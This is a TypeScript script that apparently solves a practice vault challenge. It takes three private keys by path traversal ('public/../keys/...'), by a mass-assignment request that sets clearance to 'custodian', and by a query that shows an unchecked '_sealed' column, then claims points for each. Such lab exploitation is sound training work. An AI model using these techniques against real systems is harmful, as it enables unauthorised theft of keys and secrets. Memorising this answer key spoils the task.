// main.ts: take the first three keys of the Tendrelo vault.
//
// The vault holds one private key to a tier, in tiers 1 to 3, and the house planted one weakness behind each. The
// vault's source is public in the dev kit, so every step below follows the planted flaw instead of guessing:
//
//   tier 1  files() checks that the name starts with "public/" and then normalises "/srv/vault/" + name, so ".." folds
//           the path back up out of public/ and into keys/.
//   tier 2  account_() copies every field of the request body into the account, not only display_name, so clearance
//           can be set to "custodian" and the sealed custody file opens.
//   tier 3  runQuery() checks only the first column a query shows, then prints every column it was asked for, so a
//           second column named _sealed comes back from the accounts table.
//
// The kit makes seven requests, one at a time, each awaited whole before the next: the vault counts requests, not
// time, and a replay must send exactly the same bytes, so nothing here reads a clock, draws a random number or runs
// two requests at once. No key is written down: a practice vault draws a fresh key every start, so every key this
// program claims is the one the vault just handed it.

const base = (process.env.MAKEFUN_ENV_URL || '').replace(/\/+$/, '');
if (base === '') throw new Error('MAKEFUN_ENV_URL is not set');

// One request to the vault, answered whole. A body, when there is one, is the compact JSON the vault counts: no spaces
// in it, so each request costs only the target and the body it needs.
async function vaultCall(method, target, body) {
  const init = body === undefined ? { method } : { method, body };
  const answer = await fetch(base + target, init);
  const text = await answer.text();
  if (answer.status !== 200) {
    throw new Error(method + ' ' + target + ' answered ' + answer.status + ': ' + text.trim());
  }
  let parsed;
  try {
    parsed = JSON.parse(text);
  } catch {
    throw new Error(method + ' ' + target + ' answered something that is not JSON: ' + text.slice(0, 120));
  }
  if (parsed === null || typeof parsed !== 'object' || Array.isArray(parsed)) {
    throw new Error(method + ' ' + target + ' answered ' + typeof parsed + ', not a JSON object');
  }
  return parsed;
}

// A key arrives as text, and the file tree keeps a trailing newline at the end of its files: trim before claiming, or
// the vault reads the WIF as malformed and refuses the claim with a 400 that still costs wire bytes.
function keyOf(value, where) {
  if (typeof value !== 'string') throw new Error(where + ' is not text');
  const key = value.trim();
  if (key === '') throw new Error(where + ' is empty');
  return key;
}

// Claim one tier and hold the vault to its answer. A claim that does not come back correct means the key was wrong:
// stopping there keeps a wrong claim out of the record, where it would cost more than the point it lost.
async function claim(tier, key) {
  const answer = await vaultCall('POST', '/v1/claim', JSON.stringify({ tier, key }));
  if (answer.tier !== tier || answer.correct !== true) {
    throw new Error('tier ' + tier + ' was refused: ' + JSON.stringify(answer));
  }
  process.stdout.write('tier ' + tier + ': claimed' + (answer.first === true ? ' first' : '') + '\n');
}

// Tier 1, one request: the name starts with "public/" to pass the check, and ".." walks the normalised path up out of
// public/ to /srv/vault/keys/tier-01.wif, where the vault keeps the tier-1 key.
async function takeTierOne() {
  const file = await vaultCall('GET', '/v1/files?name=public/../keys/tier-01.wif');
  await claim(1, keyOf(file.text, 'the tier-1 file'));
}

// Tier 2, two requests: the account route copies every field it is given, so one POST sets clearance along with the
// name, and the sealed custody file then answers with the tier-2 key. display_name is required and must be 1 to 64
// characters: one character is enough, and it is the cheapest it can be.
async function takeTierTwo() {
  const body = JSON.stringify({ display_name: 'a', clearance: 'custodian' });
  const account = await vaultCall('POST', '/v1/account', body);
  const clearance = account.account === undefined ? undefined : account.account.clearance;
  if (clearance !== 'custodian') throw new Error('the account still holds clearance ' + String(clearance));
  const sealed = await vaultCall('GET', '/v1/custody/sealed');
  const wif = sealed.sealed === undefined ? undefined : sealed.sealed.wif;
  await claim(2, keyOf(wif, 'the sealed custody file'));
}

// Tier 3, one request: the query shows "name" first, a visible column that passes the check, and then "_sealed", which
// is not checked and is printed anyway. plan = "custody" matches the treasury desk alone.
const TIER_THREE_QUERY = 'find accounts where plan="custody" show name,_sealed';

async function takeTierThree() {
  const found = await vaultCall('POST', '/v1/query', JSON.stringify({ q: TIER_THREE_QUERY }));
  if (!Array.isArray(found.rows) || found.rows.length !== 1) {
    throw new Error('the query matched ' + (Array.isArray(found.rows) ? found.rows.length : 'no') + ' rows, not 1');
  }
  await claim(3, keyOf(found.rows[0]._sealed, 'the treasury desk row'));
}

async function main() {
  await takeTierOne();
  await takeTierTwo();
  await takeTierThree();
  // Tiers 1, 2 and 3 are worth 1, 2 and 3 points: six in all, the whole vault.
  process.stdout.write('tiers 1-3 claimed: 6 of 6 points\n');
}

main().catch((err) => {
  process.stderr.write('the heist stopped: ' + err.message + '\n');
  process.exitCode = 1;
});
